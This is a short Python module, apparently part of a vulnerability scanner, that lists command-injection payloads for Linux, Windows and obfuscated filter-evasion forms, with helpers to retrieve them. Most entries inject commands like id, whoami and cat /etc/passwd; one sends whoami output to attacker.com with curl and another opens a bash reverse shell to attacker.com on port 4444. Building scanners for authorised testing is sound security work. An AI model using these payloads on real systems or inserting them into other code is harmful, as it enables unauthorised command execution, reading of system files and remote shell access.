"""
RCE Vulnerability Module - Payloads & Techniques

Everything related to Remote Code Execution scanning.

Author: V-8 Security Research Team
"""

from typing import List, Dict


PAYLOADS: Dict[str, List[str]] = {
    "linux": [
        "; id",
        "| id",
        "|| id",
        "&& id",
        "; cat /etc/passwd",
        "| cat /etc/passwd",
        "; whoami",
        "| whoami",
        "`id`",
        "$(id)",
        "; ls -la",
        "; uname -a",
        "; curl http://attacker.com/$(whoami)",
        "; bash -i >& /dev/tcp/attacker.com/4444 0>&1",
        "${IFS}cat${IFS}/etc/passwd",
        ";{cat,/etc/passwd}",
    ],
    "windows": [
        "& whoami",
        "| whoami",
        "|| whoami",
        "&& whoami",
        "& dir",
        "& type C:\\Windows\\win.ini",
        "& net user",
        "& ipconfig",
        "| powershell -c whoami",
        "& cmd /c whoami",
    ],
    "obfuscated": [
        "/???/??t /???/??ss??",
        "w'h'o'am'i",
        'w"h"o"a"m"i',
        "${PATH:0:1}bin${PATH:0:1}id",
        "i$()d",
        "i''d",
        "c''at /''etc/''passwd",
    ],
}


def get_all_payloads() -> List[str]:
    result = []
    for category in PAYLOADS.values():
        result.extend(category)
    return result


def get_category(category: str) -> List[str]:
    return PAYLOADS.get(category, [])


__all__ = ['PAYLOADS', 'get_all_payloads', 'get_category']
